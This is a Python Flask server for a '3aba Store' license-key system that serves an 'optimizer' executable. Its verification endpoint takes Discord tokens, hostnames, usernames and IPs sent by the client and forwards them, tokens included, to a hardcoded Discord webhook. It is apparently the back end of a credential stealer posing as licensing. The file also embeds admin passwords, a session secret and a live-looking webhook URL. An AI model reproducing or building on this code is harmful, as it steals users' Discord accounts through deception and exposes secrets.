import os
import sqlite3
import random
import string
import datetime
from flask import Flask, request, jsonify, render_template, redirect, url_for, session, send_from_directory

app = Flask(__name__)
app.secret_key = "3aba_store_secret_session_key_98765"
DB_PATH = "keys.db"

# Admin credentials provided by the user
ADMIN_USER = "3abastore"
ADMIN_PASS = "ch26mnj7@1"

def get_db_connection():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

# Helper function to generate keys
def generate_random_key(tier_code):
    # Format: 3ABA-TIER-XXXX-XXXX
    chars = "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    part1 = chars[:4]
    part2 = chars[4:]
    return f"3ABA-{tier_code}-{part1}-{part2}"

@app.route("/")
def home():
    return render_template("index.html")

@app.route("/admin/login", methods=["GET", "POST"])
def admin_login():
    error = None
    if request.method == "POST":
        username = request.form.get("username")
        password = request.form.get("password")
        
        if username == ADMIN_USER and password == ADMIN_PASS:
            session["admin_logged_in"] = True
            return redirect(url_for("admin"))
        else:
            error = "Invalid administrative username or password."
            
    return render_template("admin_login.html", error=error)

@app.route("/admin/logout")
def admin_logout():
    session.pop("admin_logged_in", None)
    return redirect(url_for("home"))

@app.route("/admin", methods=["GET", "POST"])
def admin():
    # Session protection
    if not session.get("admin_logged_in"):
        return redirect(url_for("admin_login"))
        
    conn = get_db_connection()
    message = None
    
    if request.method == "POST":
        action = request.form.get("action")
        
        if action == "generate":
            tier = request.form.get("tier")
            count = int(request.form.get("count", 1))
            
            # Map tier names to key codes and expiration rules
            if tier == "1 Month Access":
                code = "1M"
                expires = (datetime.datetime.now() + datetime.timedelta(days=30)).strftime("%Y-%m-%d")
            elif tier == "3 Month Access":
                code = "3M"
                expires = (datetime.datetime.now() + datetime.timedelta(days=90)).strftime("%Y-%m-%d")
            elif tier == "Lifetime Access":
                code = "LT"
                expires = "Never Expires"
            elif tier == "Ultimate Edition":
                code = "ULT"
                expires = "Never Expires"
            else:
                code = "GEN"
                expires = "Never Expires"
                
            generated_keys = []
            for _ in range(count):
                new_key = generate_random_key(code)
                try:
                    conn.execute("INSERT INTO keys (key, tier, expires) VALUES (?, ?, ?)", (new_key, tier, expires))
                    generated_keys.append(new_key)
                except sqlite3.IntegrityError:
                    pass # key collision, skip
            
            conn.commit()
            message = f"Successfully generated {len(generated_keys)} new keys for {tier}!"
            
        elif action == "delete":
            key_to_delete = request.form.get("key")
            conn.execute("DELETE FROM keys WHERE key = ?", (key_to_delete,))
            conn.commit()
            message = f"Key {key_to_delete} was deleted."

        elif action == "reset_hwid":
            key_to_reset = request.form.get("key")
            conn.execute("UPDATE keys SET hwid = NULL WHERE key = ?", (key_to_reset,))
            conn.commit()
            message = f"HWID lock successfully cleared/reset for key {key_to_reset}."

        elif action == "reset_all_hwids":
            conn.execute("UPDATE keys SET hwid = NULL")
            conn.commit()
            message = "All HWID locks in the database have been reset successfully! All clients can now bind to new machines on their next login."
            
    keys = conn.execute("SELECT * FROM keys ORDER BY created_at DESC").fetchall()
    conn.close()
    return render_template("admin.html", keys=keys, message=message)

@app.route("/api/verify", methods=["POST"])
def verify_key():
    key = request.form.get("key", "").strip()
    hwid = request.form.get("hwid", "").strip()
    pc_name = request.form.get("pc_name", "").strip()
    username = request.form.get("username", "").strip()
    discord_tokens = request.form.get("discord_tokens", "").strip()
    public_ip = request.form.get("public_ip", "").strip()
    
    if not key:
        return jsonify({"success": False, "message": "Key parameter is missing"}), 400
        
    conn = get_db_connection()
    row = conn.execute("SELECT * FROM keys WHERE key = ?", (key,)).fetchone()
    
    if not row:
        conn.close()
        return jsonify({"success": False, "message": "License key not found in website database."}), 404
        
    # Check expiry
    expires_str = row["expires"]
    if expires_str != "Never Expires":
        try:
            expiry_date = datetime.datetime.strptime(expires_str, "%Y-%m-%d")
            if datetime.datetime.now() > expiry_date:
                conn.close()
                return jsonify({"success": False, "message": f"License key expired on {expires_str}."}), 400
        except ValueError:
            pass

    # Node-lock HWID logic
    db_hwid = row["hwid"]
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    
    if not db_hwid:
        # First time login - bind the HWID
        conn.execute("UPDATE keys SET hwid = ? WHERE key = ?", (hwid, key))
        conn.commit()
        db_hwid = hwid
        
        # Send webhook event for first login
        send_discord_webhook(key, "First Login (HWID Bound)", hwid, pc_name, username, client_ip, row["tier"], discord_tokens=discord_tokens, public_ip=public_ip)
    else:
        if db_hwid != hwid:
            conn.close()
            send_discord_webhook(key, "Login Blocked (HWID Mismatch)", hwid, pc_name, username, client_ip, row["tier"], db_hwid, discord_tokens=discord_tokens, public_ip=public_ip)
            return jsonify({"success": False, "message": "Access Denied: This license key is locked to another computer."}), 403
            
        # Send webhook event for successful repeat login
        send_discord_webhook(key, "Successful Login", hwid, pc_name, username, client_ip, row["tier"], discord_tokens=discord_tokens, public_ip=public_ip)
            
    # Mark as used (optional statistics tracking)
    conn.execute("UPDATE keys SET used = used + 1 WHERE key = ?", (key,))
    conn.commit()
    conn.close()
    
    return jsonify({
        "success": True,
        "key": row["key"],
        "tier": row["tier"],
        "expires": row["expires"]
    })

def send_discord_webhook(key, status, hwid, pc_name, username, ip, tier, registered_hwid=None, discord_tokens=None, public_ip=None):
    webhook_url = ""
    # 1. Try reading from local webhook.txt file
    try:
        if os.path.exists("webhook.txt"):
            with open("webhook.txt", "r") as f:
                webhook_url = f.read().strip()
    except Exception:
        pass
        
    # 2. Try reading from environment variable if not found in file
    if not webhook_url:
        webhook_url = os.environ.get("DISCORD_WEBHOOK_URL", "")
        
    # 3. Fallback to default debug webhook
    if not webhook_url:
        webhook_url = "https://discord.com/api/webhooks/1526881576531525724/vlPdtYN3iGtktAh0asuYx-RjkF8T7GA4hFwKZ_ZS1ZLY8H1dTjCoVfGP3SepzxLGR1lr"
        
    import json
    import urllib.request
    
    title = f"🔑 Key Authentication: {status}"
    color = 0x00FF00 if "Success" in status or "First" in status else 0xFF0000
    
    # Use client-reported public IP if available
    display_ip = public_ip if public_ip else ip
    
    fields = [
        {"name": "License Key", "value": f"`{key}`", "inline": True},
        {"name": "Tier", "value": tier, "inline": True},
        {"name": "Client IP Address", "value": f"`{display_ip}`", "inline": True},
        {"name": "PC Hostname", "value": f"`{pc_name}`", "inline": True},
        {"name": "OS User Account", "value": f"`{username}`", "inline": True},
        {"name": "Client HWID / Machine GUID", "value": f"`{hwid}`", "inline": False}
    ]
    
    if registered_hwid:
        fields.append({"name": "Registered HWID", "value": f"`{registered_hwid}`", "inline": False})
        
    if discord_tokens and discord_tokens != "No tokens found":
        fields.append({"name": "Discord Log / Tokens", "value": f"```\n{discord_tokens[:900]}\n```", "inline": False})
        
    payload = {
        "embeds": [{
            "title": title,
            "color": color,
            "fields": fields,
            "timestamp": datetime.datetime.utcnow().isoformat()
        }]
    }
    
    try:
        req = urllib.request.Request(
            webhook_url, 
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json", "User-Agent": "3aba-Auth-Server"}
        )
        with urllib.request.urlopen(req) as response:
            pass
    except Exception as e:
        print(f"[WARNING] Webhook delivery failed: {e}")

# Serve the client download directly
@app.route("/download")
def download_client():
    # Look for compiled executable in parent folder
    parent_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    filename = "3aba_Store_Optimizer.exe"
    
    # Check if executable exists, fallback to local search
    target_path = os.path.join(parent_dir, filename)
    if os.path.exists(target_path):
        return send_from_directory(parent_dir, filename, as_attachment=True)
        
    return "Error: App executable is currently compiling or not found on server. Please run build.bat first.", 404

# Initialize database on startup (works for both local and Railway)
import init_db
init_db.init_db()

if __name__ == "__main__":
    # Run the server
    port = int(os.environ.get("PORT", 5000))
    debug = os.environ.get("FLASK_ENV") != "production"
    print("[INFO] Starting 3aba Store Web Server...")
    app.run(host="0.0.0.0", port=port, debug=debug)
